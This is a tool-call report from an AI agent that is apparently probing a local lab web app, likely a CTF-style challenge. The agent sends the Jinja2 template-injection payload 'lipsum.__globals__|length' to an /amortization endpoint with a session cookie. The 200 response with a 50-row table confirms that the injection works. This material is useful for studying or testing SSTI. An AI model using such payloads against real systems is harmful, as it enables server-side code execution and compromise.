# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-2-4
- **Identifier**: test_lipsum_globals_access
- **Call ID**: 3If4GtZler2q91Xm1ID2XOfDJBX

## Parameters

Parameter generation took **8.91s**

### Raw AI Response

``````````
```json
{
  "@action": "call-tool",
  "tool": "do_http_request",
  "identifier": "test_lipsum_globals_access",
  "call_expectations": "~3s, 若返回200则lipsum.__globals__可访问(返回random模块全局变量数量作为行数); 若500则属性链某环节不可用; 若400则含被过滤字符",
  "params": {
    "url": "http://127.0.0.1:32793/amortization",
    "method": "GET",
    "headers": "Cookie: session=eyJ1c2VyX2lkIjoxfQ.apTdPQ.pcqXVadE7yNZnhKD_PemOcW-fEA",
    "query-params": "term=lipsum.__globals__|length",
    "redirect-times": 0,
    "show-request": "yes",
    "timeout": 10
  }
}
```
``````````

### Parsed Parameters (YAML)

``````````yaml
headers: 'Cookie: session=eyJ1c2VyX2lkIjoxfQ.apTdPQ.pcqXVadE7yNZnhKD_PemOcW-fEA'
https: auto
method: GET
query-params: term=lipsum.__globals__|length
redirect-times: 0
show-request: "yes"
timeout: 10
url: http://127.0.0.1:32793/amortization
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32793/amortization)
[info] request packet (286 bytes):
GET /amortization?term=lipsum.__globals__%7Clength HTTP/1.1
Host: 127.0.0.1:32793
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: session=eyJ1c2VyX2lkIjoxfQ.apTdPQ.pcqXVadE7yNZnhKD_PemOcW-fEA


[info] remote 127.0.0.1:32793 is open
[info] dns: 120ns, connect: 432.15µs, server: 5.281167ms, total: 16.539665ms
[info] response: HTTP/1.1 200 OK (body size: 8524)
[info] request packet [size:286] saved to /home/djx/yakit-projects/temp/http-request-737817739.txt
[info] response packet [size:8763] saved to /home/djx/yakit-projects/temp/http-response-599269840.txt
[info] response packet (8763 bytes):
HTTP/1.1 200 OK
Server: Werkzeug/3.1.8 Python/3.9.25
Date: Thu, 03 Dec 2026 02:10:16 GMT
Content-Type: text/html; charset=utf-8
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Connection: close
Content-Length: 8524


<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Amortization Table</title>
    <i>This feature is not yet fully implented.</i>
    <style>
        table {
            width: 100%;
            border-collapse: collapse;
            margin-top: 20px;
        }
        th, td {
            border: 1px solid black;
            padding: 8px;
            text-align: center;
        }
    </style>
</head>
<body>
    <h2>Amortization Table</h2>
    <table id="paymentTable">
        <thead>
            <tr>
                <th>Payment Number</th>
                <th>Principal</th>
                <th>Interest</th>
            </tr>
        </thead>
        <tbody>
            
                <tr>
                    <td>1</td>
                    <td>N/A</td>
                    <td>N/A</td>
                </tr>
            
                <tr>
                    <td>2</td>
                    <td>N/A</td>
                    <td>N/A</td>
                </tr>
            
                <tr>
                    <td>3</td>
                    <td>N/A</td>
                    <td>N/A</td>
                </tr>
            
                <tr>
                    <td>4</td>
                    <td>N/A</td>
                    <td>N/A</td>
                </tr>
            
                <tr>
                    <td>5</td>
                    <td>N/A</td>
                    <td>N/A</td>
                </tr>
            
                <tr>
                    <td>6</td>
                    <td>N/A</td>
                    <td>N/A</td>
                </tr>
            
                <tr>
                    <td>7</td>
                    <td>N/A</td>
                    <td>N/A</td>
                </tr>
            
                <tr>
                    <td>8</td>
                    <td>N/A</td>
                    <td>N/A</td>
                </tr>
            
                <tr>
                    <td>9</td>
                    <td>N/A</td>
                    <td>N/A</td>
                </tr>
            
                <tr>
                    <td>10</td>
                    <td>N/A</td>
                    <td>N/A</td>
                </tr>
            
                <tr>
                    <td>11</td>
                    <td>N/A</td>
                    <td>N/A</td>
                </tr>
            
                <tr>
                    <td>12</td>
                    <td>N/A</td>
                    <td>N/A</td>
                </tr>
            
                <tr>
                    <td>13</td>
                    <td>N/A</td>
                    <td>N/A</td>
                </tr>
            
                <tr>
                    <td>14</td>
                    <td>N/A</td>
                    <td>N/A</td>
                </tr>
            
                <tr>
                    <td>15</td>
                    <td>N/A</td>
                    <td>N/A</td>
                </tr>
            
                <tr>
                    <td>16</td>
                    <td>N/A</td>
                    <td>N/A</td>
                </tr>
            
                <tr>
                    <td>17</td>
                    <td>N/A</td>
                    <td>N/A</td>
                </tr>
            
                <tr>
                    <td>18</td>
                    <td>N/A</td>
                    <td>N/A</td>
                </tr>
            
                <tr>
                    <td>19</td>
                    <td>N/A</td>
                    <td>N/A</td>
                </tr>
            
                <tr>
                    <td>20</td>
                    <td>N/A</td>
                    <td>N/A</td>
                </tr>
            
                <tr>
                    <td>21</td>
                    <td>N/A</td>
                    <td>N/A</td>
                </tr>
            
                <tr>
                    <td>22</td>
                    <td>N/A</td>
                    <td>N/A</td>
                </tr>
            
                <tr>
                    <td>23</td>
                    <td>N/A</td>
                    <td>N/A</td>
                </tr>
            
                <tr>
                    <td>24</td>
                    <td>N/A</td>
                    <td>N/A</td>
                </tr>
            
                <tr>
                    <td>25</td>
                    <td>N/A</td>
                    <td>N/A</td>
                </tr>
            
                <tr>
                    <td>26</td>
                    <td>N/A</td>
                    <td>N/A</td>
                </tr>
            
                <tr>
                    <td>27</td>
                    <td>N/A</td>
                    <td>N/A</td>
                </tr>
            
                <tr>
                    <td>28</td>
                    <td>N/A</td>
                    <td>N/A</td>
                </tr>
            
                <tr>
                    <td>29</td>
                    <td>N/A</td>
                    <td>N/A</td>
                </tr>
            
                <tr>
                    <td>30</td>
                    <td>N/A</td>
                    <td>N/A</td>
                </tr>
            
                <tr>
                    <td>31</td>
                    <td>N/A</td>
                    <td>N/A</td>
                </tr>
            
                <tr>
                    <td>32</td>
                    <td>N/A</td>
                    <td>N/A</td>
                </tr>
            
                <tr>
                    <td>33</td>
                    <td>N/A</td>
                    <td>N/A</td>
                </tr>
            
                <tr>
                    <td>34</td>
                    <td>N/A</td>
                    <td>N/A</td>
                </tr>
            
                <tr>
                    <td>35</td>
                    <td>N/A</td>
                    <td>N/A</td>
                </tr>
            
                <tr>
                    <td>36</td>
                    <td>N/A</td>
                    <td>N/A</td>
                </tr>
            
                <tr>
                    <td>37</td>
                    <td>N/A</td>
                    <td>N/A</td>
                </tr>
            
                <tr>
                    <td>38</td>
                    <td>N/A</td>
                    <td>N/A</td>
                </tr>
            
                <tr>
                    <td>39</td>
                    <td>N/A</td>
                    <td>N/A</td>
                </tr>
            
                <tr>
                    <td>40</td>
                    <td>N/A</td>
                    <td>N/A</td>
                </tr>
            
                <tr>
                    <td>41</td>
                    <td>N/A</td>
                    <td>N/A</td>
                </tr>
            
                <tr>
                    <td>42</td>
                    <td>N/A</td>
                    <td>N/A</td>
                </tr>
            
                <tr>
                    <td>43</td>
                    <td>N/A</td>
                    <td>N/A</td>
                </tr>
            
                <tr>
                    <td>44</td>
                    <td>N/A</td>
                    <td>N/A</td>
                </tr>
            
                <tr>
                    <td>45</td>
                    <td>N/A</td>
                    <td>N/A</td>
                </tr>
            
                <tr>
                    <td>46</td>
                    <td>N/A</td>
                    <td>N/A</td>
                </tr>
            
                <tr>
                    <td>47</td>
                    <td>N/A</td>
                    <td>N/A</td>
                </tr>
            
                <tr>
                    <td>48</td>
                    <td>N/A</td>
                    <td>N/A</td>
                </tr>
            
                <tr>
                    <td>49</td>
                    <td>N/A</td>
                    <td>N/A</td>
                </tr>
            
                <tr>
                    <td>50</td>
                    <td>N/A</td>
                    <td>N/A</td>
                </tr>
            
        </tbody>
    </table>
</body>
</html>
    
``````````

## STDERR

(empty)
